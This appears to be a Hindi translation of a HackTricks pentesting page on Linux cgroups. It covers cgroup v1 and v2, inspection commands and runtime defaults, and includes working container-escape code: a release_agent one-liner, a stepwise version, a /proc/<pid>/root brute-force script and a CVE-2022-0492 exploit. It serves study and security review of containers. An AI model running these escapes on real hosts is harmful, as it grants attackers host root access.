# cgroups

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>अवलोकन

Linux **कंट्रोल ग्रुप** कर्नेल का वह तंत्र है जिसका उपयोग प्रक्रियाओं को लेखांकन, सीमित करने, प्राथमिकता देने और नीतियों को लागू करने के लिए समूहों में बाँटने हेतु किया जाता है। यदि नेमस्पेस मुख्यतः संसाधनों के दृश्य को अलग रखने के बारे में हैं, तो cgroups मुख्यतः यह नियंत्रित करने के बारे में हैं कि प्रक्रियाओं का एक समूह उन संसाधनों में से **कितना** उपयोग कर सकता है और, कुछ मामलों में, वह **किन वर्गों के संसाधनों** के साथ परस्पर क्रिया कर सकता है। कंटेनर लगातार cgroups पर निर्भर रहते हैं, भले ही उपयोगकर्ता उन्हें सीधे कभी न देखे, क्योंकि लगभग हर आधुनिक रनटाइम को कर्नेल को यह बताने का तरीका चाहिए होता है कि "ये प्रक्रियाएँ इस वर्कलोड की हैं, और इन पर ये संसाधन नियम लागू होते हैं"।

इसीलिए कंटेनर इंजन नए कंटेनर को उसके अपने cgroup उपवृक्ष में रखते हैं। प्रक्रिया वृक्ष वहाँ पहुँचने के बाद, रनटाइम मेमोरी की सीमा तय कर सकता है, PID की संख्या सीमित कर सकता है, CPU उपयोग को भार दे सकता है, I/O को नियंत्रित कर सकता है और डिवाइस तक पहुँच को प्रतिबंधित कर सकता है। उत्पादन परिवेश में, यह बहु-किरायेदार सुरक्षा और सामान्य परिचालन स्वच्छता—दोनों के लिए आवश्यक है। पर्याप्त संसाधन नियंत्रणों के बिना कोई कंटेनर इतनी मेमोरी इस्तेमाल कर सकता है कि वह समाप्त हो जाए, सिस्टम को प्रक्रियाओं से भर सकता है, या CPU और I/O पर एकाधिकार जमा सकता है—जिससे होस्ट या पड़ोसी वर्कलोड अस्थिर हो सकते हैं।

सुरक्षा के दृष्टिकोण से, cgroups दो अलग-अलग कारणों से महत्वपूर्ण हैं। पहला, खराब या अनुपस्थित संसाधन सीमाएँ सेवा-अस्वीकरण हमलों को आसान बनाती हैं। दूसरा, cgroup की कुछ सुविधाओं ने—विशेष रूप से पुराने **cgroup v1** सेटअप में—ऐतिहासिक रूप से शक्तिशाली कंटेनर-ब्रेकआउट तरीके उपलब्ध कराए हैं, जब उन्हें कंटेनर के भीतर से लिखा जा सकता था।

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 बनाम v2

व्यवहार में cgroup के दो प्रमुख मॉडल हैं। **cgroup v1** कई कंट्रोलर पदानुक्रम प्रदान करता है, और पुराने एक्सप्लॉइट लेख अक्सर वहाँ उपलब्ध अजीब और कभी-कभी जरूरत से ज़्यादा शक्तिशाली अर्थविज्ञान पर केंद्रित होते हैं। **cgroup v2** अधिक एकीकृत पदानुक्रम और आम तौर पर अधिक साफ़ व्यवहार प्रस्तुत करता है। आधुनिक वितरणों में cgroup v2 को तेजी से प्राथमिकता दी जा रही है, लेकिन मिश्रित या पुराने परिवेश अब भी मौजूद हैं, इसलिए वास्तविक प्रणालियों की समीक्षा करते समय दोनों मॉडल प्रासंगिक रहते हैं।

यह अंतर मायने रखता है, क्योंकि कंटेनर-ब्रेकआउट की कुछ सबसे प्रसिद्ध घटनाएँ—जैसे cgroup v1 में **`release_agent`** का दुरुपयोग—बहुत विशिष्ट रूप से पुराने cgroup व्यवहार से जुड़ी हैं। जो पाठक किसी ब्लॉग पर cgroup एक्सप्लॉइट देखकर उसे आधुनिक, केवल cgroup v2 वाली प्रणाली पर बिना सोचे-समझे लागू करता है, उसे इस बात की गलत समझ हो सकती है कि लक्ष्य प्रणाली पर वास्तव में क्या संभव है।

विरासत में मिले माइग्रेशन डिस्क्रिप्टर से जुड़े cgroup v2 नेमस्पेस-एंट्री के दुरुपयोग के लिए, [cgroup नेमस्पेस](namespaces/cgroup-namespace.md#inherited-cgroup-v2-migration-descriptors) देखें।

## <span class="translation-source-anchor" id="inspection"></span>निरीक्षण

यह जानने का सबसे तेज़ तरीका कि आपका मौजूदा शेल कहाँ स्थित है, यह है:

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

`/proc/self/cgroup` फ़ाइल वर्तमान प्रक्रिया से जुड़े cgroup पथ दिखाती है। आधुनिक cgroup v2 होस्ट पर, आपको अक्सर एकीकृत प्रविष्टि दिखाई देगी। पुराने या हाइब्रिड होस्ट पर, आपको कई v1 कंट्रोलर पथ दिखाई दे सकते हैं। पथ पता चल जाने के बाद, सीमाएँ और मौजूदा उपयोग देखने के लिए आप `/sys/fs/cgroup` के अंतर्गत संबंधित फ़ाइलों का निरीक्षण कर सकते हैं।

cgroup v2 होस्ट पर, निम्न कमांड उपयोगी हैं:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

ये फ़ाइलें दिखाती हैं कि कौन-से कंट्रोलर मौजूद हैं और उनमें से कौन-से चाइल्ड cgroups को सौंपे गए हैं। यह प्रतिनिधायन मॉडल rootless और systemd-प्रबंधित परिवेशों में महत्वपूर्ण है, जहाँ रनटाइम केवल cgroup की उस कार्यक्षमता को नियंत्रित कर सकता है जिसे पैरेंट हाइरार्की वास्तव में सौंपती है।

## <span class="translation-source-anchor" id="lab"></span>लैब

व्यवहार में cgroups को देखने का एक तरीका है, मेमोरी-सीमित कंटेनर चलाना:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

आप PID-सीमित कंटेनर भी आज़मा सकते हैं:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

ये उदाहरण उपयोगी हैं, क्योंकि ये रनटाइम फ़्लैग को कर्नेल के फ़ाइल इंटरफ़ेस से जोड़ने में मदद करते हैं। रनटाइम जादू से नियम लागू नहीं करता; वह संबंधित cgroup सेटिंग लिखता है और फिर कर्नेल को प्रोसेस ट्री पर उन्हें लागू करने देता है।

## <span class="translation-source-anchor" id="runtime-usage"></span>रनटाइम में उपयोग

Docker, Podman, containerd और CRI-O—सभी सामान्य संचालन के हिस्से के रूप में cgroups पर निर्भर करते हैं। आमतौर पर अंतर इस बात में नहीं होता कि वे cgroups का उपयोग करते हैं या नहीं, बल्कि **वे कौन-से डिफ़ॉल्ट चुनते हैं**, **वे systemd के साथ कैसे काम करते हैं**, **rootless प्रतिनिधायन कैसे काम करता है**, और **कॉन्फ़िगरेशन का कितना हिस्सा इंजन स्तर पर बनाम ऑर्केस्ट्रेशन स्तर पर नियंत्रित होता है**।

Kubernetes में, संसाधन अनुरोध और सीमाएँ अंततः नोड पर cgroup कॉन्फ़िगरेशन बन जाती हैं। Pod YAML से लेकर कर्नेल द्वारा लागू किए जाने तक का रास्ता kubelet, CRI रनटाइम और OCI रनटाइम से होकर गुजरता है, लेकिन नियम को अंततः लागू करने वाला कर्नेल तंत्र अब भी cgroups ही हैं। Incus/LXC परिवेशों में भी cgroups का व्यापक उपयोग होता है, खासकर इसलिए कि सिस्टम कंटेनर अक्सर अधिक समृद्ध प्रोसेस ट्री और VM-जैसी परिचालन अपेक्षाएँ रखते हैं।

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>गलत कॉन्फ़िगरेशन और कंटेनर से बाहर निकलना

cgroup सुरक्षा का पारंपरिक मुद्दा लिखने योग्य **cgroup v1 `release_agent`** तंत्र है। इस मॉडल में, यदि कोई हमलावर सही cgroup फ़ाइलों में लिख सकता हो, `notify_on_release` सक्षम कर सकता हो और `release_agent` में दर्ज पथ को नियंत्रित कर सकता हो, तो cgroup खाली होने पर कर्नेल होस्ट के शुरुआती नेमस्पेस में हमलावर द्वारा चुना गया पथ निष्पादित कर सकता था। इसीलिए पुराने लेखन cgroup कंट्रोलर को लिखने की अनुमति, माउंट विकल्पों और नेमस्पेस/क्षमता संबंधी स्थितियों पर इतना ध्यान देते हैं।

`release_agent` उपलब्ध न होने पर भी, cgroup की गलतियाँ मायने रखती हैं। ज़रूरत से अधिक व्यापक डिवाइस पहुँच के कारण होस्ट डिवाइस कंटेनर से पहुँच योग्य हो सकते हैं। मेमोरी और PID सीमाएँ न होने पर साधारण कोड निष्पादन होस्ट पर DoS का कारण बन सकता है। rootless परिदृश्यों में कमज़ोर cgroup प्रतिनिधायन भी रक्षकों को यह मानने में भ्रमित कर सकता है कि कोई प्रतिबंध लागू है, जबकि रनटाइम उसे लागू ही नहीं कर पाया था।

### <span class="translation-source-anchor" id="release_agent-background"></span>`release_agent` की पृष्ठभूमि

`release_agent` तकनीक केवल **cgroup v1** पर लागू होती है। मूल विचार यह है कि जब cgroup की आख़िरी प्रक्रिया बाहर निकलती है और `notify_on_release=1` सेट होता है, तो कर्नेल उस प्रोग्राम को निष्पादित करता है जिसका पथ `release_agent` में दर्ज होता है। यह निष्पादन **होस्ट के शुरुआती नेमस्पेस में** होता है; इसी कारण लिखने योग्य `release_agent` कंटेनर से बाहर निकलने का एक साधन बन जाता है।

इस तकनीक के काम करने के लिए, हमलावर को आम तौर पर इन चीज़ों की ज़रूरत होती है:

- लिखने योग्य **cgroup v1** पदानुक्रम
- चाइल्ड cgroup बनाने या इस्तेमाल करने की क्षमता
- `notify_on_release` सेट करने की क्षमता
- `release_agent` में कोई पाथ लिखने की क्षमता
- ऐसा पाथ, जो होस्ट के नज़रिये से किसी निष्पादन योग्य फ़ाइल तक जाता हो

### <span class="translation-source-anchor" id="classic-poc"></span>क्लासिक PoC

ऐतिहासिक एक-पंक्ति वाला PoC यह है:<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

यह PoC `release_agent` में पेलोड का पाथ लिखता है, cgroup रिलीज़ को ट्रिगर करता है, और फिर होस्ट पर बनाई गई आउटपुट फ़ाइल को पढ़ता है।

### <span class="translation-source-anchor" id="readable-walk-through"></span>आसानी से समझने के लिए चरणबद्ध विवरण

इसी विचार को चरणों में बाँटने पर समझना आसान होता है।<sup>[[1]](#references)</sup>

1. लिखने योग्य cgroup बनाएँ और तैयार करें:

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. कंटेनर फ़ाइल सिस्टम से मेल खाने वाला होस्ट पाथ पहचानें:

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. ऐसा पेलोड रखें, जो होस्ट पाथ से दिखाई दे:

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. cgroup को खाली करके निष्पादन ट्रिगर करें:

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

इसका नतीजा होता है कि पेलोड होस्ट पर, होस्ट के रूट विशेषाधिकारों के साथ निष्पादित होता है। वास्तविक एक्सप्लॉइट में, पेलोड आम तौर पर एक प्रमाण फ़ाइल लिखता है, रिवर्स शेल शुरू करता है या होस्ट की स्थिति में बदलाव करता है।

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>`/proc/<pid>/root` का इस्तेमाल करने वाला सापेक्ष पाथ वाला रूप

कुछ परिवेशों में, कंटेनर फ़ाइल सिस्टम का होस्ट पाथ स्पष्ट नहीं होता या स्टोरेज ड्राइवर की वजह से छिपा होता है। ऐसी स्थिति में, पेलोड का पाथ `/proc/<pid>/root/...` के ज़रिए दिया जा सकता है, जहाँ `<pid>` मौजूदा कंटेनर की किसी प्रक्रिया का होस्ट PID होता है। यही सापेक्ष-पाथ वाले ब्रूट-फ़ोर्स रूप का आधार है:<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

यहाँ काम की तरकीब ब्रूट फ़ोर्स करना नहीं, बल्कि पाथ का रूप है: `/proc/<pid>/root/...` कर्नेल को होस्ट नेमस्पेस से कंटेनर फ़ाइल सिस्टम के भीतर की किसी फ़ाइल का पाथ ढूँढ़ने देता है, भले ही स्टोरेज का सीधा होस्ट पाथ पहले से मालूम न हो।

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>CVE-2022-0492 का रूप

2022 में, CVE-2022-0492 से पता चला कि cgroup v1 में `release_agent` पर लिखते समय, **प्रारंभिक** यूज़र नेमस्पेस में `CAP_SYS_ADMIN` की सही जाँच नहीं की जा रही थी। इससे असुरक्षित कर्नेलों पर इस तकनीक का इस्तेमाल करना कहीं आसान हो गया, क्योंकि cgroup पदानुक्रम को माउंट कर सकने वाली कंटेनर प्रक्रिया, होस्ट यूज़र नेमस्पेस में पहले से विशेषाधिकार प्राप्त किए बिना `release_agent` में लिख सकती थी।<sup>[[3]](#references)</sup>

न्यूनतम एक्सप्लॉइट:

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

कमज़ोर कर्नेल पर, होस्ट रूट विशेषाधिकारों के साथ `/proc/self/exe` चलाता है।

व्यावहारिक दुरुपयोग के लिए, पहले जाँचें कि क्या परिवेश में अब भी लिखने योग्य cgroup-v1 पाथ या ख़तरनाक डिवाइस तक पहुँच उपलब्ध है:

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

यदि `release_agent` मौजूद है और उसमें लिखना संभव है, तो आप पहले ही पुराने ब्रेकआउट के दायरे में हैं:

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

यदि cgroup पाथ से ही एस्केप संभव न हो, तो अगला व्यावहारिक उपयोग अक्सर सेवा-अस्वीकरण या जासूसी होता है:

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

ये कमांड तुरंत बता देते हैं कि वर्कलोड में फ़ोर्क-बम चलाने, तेज़ी से मेमोरी खपाने या लिखने योग्य पुराने cgroup इंटरफ़ेस का दुरुपयोग करने की गुंजाइश है या नहीं।

## <span class="translation-source-anchor" id="checks"></span>जाँच

किसी लक्ष्य की समीक्षा करते समय, cgroup जाँचों का उद्देश्य यह जानना है कि कौन-सा cgroup मॉडल उपयोग में है, क्या कंटेनर को लिखने योग्य कंट्रोलर पाथ दिखते हैं, और क्या `release_agent` जैसे पुराने ब्रेकआउट प्रिमिटिव प्रासंगिक भी हैं।

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

यहाँ दिलचस्प बात:

- यदि `mount | grep cgroup` से **cgroup v1** दिखता है, तो पुराने ब्रेकआउट लेख अधिक प्रासंगिक हो जाते हैं।
- यदि `release_agent` मौजूद है और उस तक पहुँच संभव है, तो उसकी तुरंत गहराई से जाँच करना उचित है।
- यदि दिखने वाली cgroup पदानुक्रम संरचना लिखने योग्य है और कंटेनर के पास शक्तिशाली क्षमताएँ भी हैं, तो परिवेश की कहीं अधिक बारीकी से समीक्षा की जानी चाहिए।

यदि आपको **cgroup v1**, लिखने योग्य कंट्रोलर माउंट और ऐसा कंटेनर मिलता है जिसके पास शक्तिशाली क्षमताएँ हैं या seccomp/AppArmor सुरक्षा कमज़ोर है, तो इस संयोजन पर सावधानीपूर्वक ध्यान देना चाहिए। cgroups को अक्सर संसाधन-प्रबंधन का एक उबाऊ विषय माना जाता है, लेकिन ऐतिहासिक रूप से वे कंटेनर से बाहर निकलने की कुछ सबसे शिक्षाप्रद प्रक्रियाओं का हिस्सा रहे हैं—ठीक इसलिए कि “संसाधन नियंत्रण” और “होस्ट पर प्रभाव” के बीच की सीमा हमेशा उतनी स्पष्ट नहीं थी, जितनी लोगों ने मान ली थी।

## <span class="translation-source-anchor" id="runtime-defaults"></span>रनटाइम के डिफ़ॉल्ट

| रनटाइम / प्लेटफ़ॉर्म | डिफ़ॉल्ट स्थिति | डिफ़ॉल्ट व्यवहार | कमज़ोर करने के आम मैन्युअल तरीके |
| --- | --- | --- | --- |
| Docker Engine | डिफ़ॉल्ट रूप से सक्षम | कंटेनरों को cgroups में स्वचालित रूप से रखा जाता है; फ़्लैग के साथ सेट न किए जाने पर संसाधन सीमाएँ वैकल्पिक होती हैं | `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight`; `--device`; `--privileged` को छोड़ना |
| Podman | डिफ़ॉल्ट रूप से सक्षम | `--cgroups=enabled` डिफ़ॉल्ट है; cgroup नेमस्पेस के डिफ़ॉल्ट cgroup संस्करण के अनुसार अलग-अलग होते हैं (cgroup v2 पर `private`, कुछ cgroup v1 सेटअप में `host`) | `--cgroups=disabled`, `--cgroupns=host`, डिवाइस तक शिथिल पहुँच, `--privileged` |
| Kubernetes | रनटाइम के माध्यम से डिफ़ॉल्ट रूप से सक्षम | नोड रनटाइम पॉड्स और कंटेनरों को cgroups में रखता है; संसाधनों पर बारीक नियंत्रण `resources.requests` / `resources.limits` पर निर्भर करता है | संसाधन अनुरोध/सीमाएँ छोड़ देना, डिवाइस तक विशेषाधिकारयुक्त पहुँच, रनटाइम का होस्ट-स्तरीय गलत कॉन्फ़िगरेशन |
| containerd / CRI-O | डिफ़ॉल्ट रूप से सक्षम | cgroups सामान्य जीवनचक्र प्रबंधन का हिस्सा हैं | ऐसे सीधे रनटाइम कॉन्फ़िगरेशन जो डिवाइस नियंत्रणों को शिथिल करते हैं या पुराने, लिखने योग्य cgroup v1 इंटरफ़ेस उपलब्ध कराते हैं |

महत्वपूर्ण अंतर यह है कि **cgroup का अस्तित्व** आमतौर पर डिफ़ॉल्ट होता है, जबकि **उपयोगी संसाधन सीमाएँ** अक्सर वैकल्पिक होती हैं, जब तक कि उन्हें स्पष्ट रूप से कॉन्फ़िगर न किया जाए।



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Docker कंटेनर से बाहर निकलने के तरीकों को समझना](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [विशेषाधिकारयुक्त कंटेनर से बाहर निकलना - Control Groups release_agent](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [नया Linux भेद्यता CVE-2022-0492, जो Cgroups को प्रभावित करती है: क्या कंटेनर बाहर निकल सकते हैं?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)
{{#include ../../../../banners/hacktricks-training.md}}
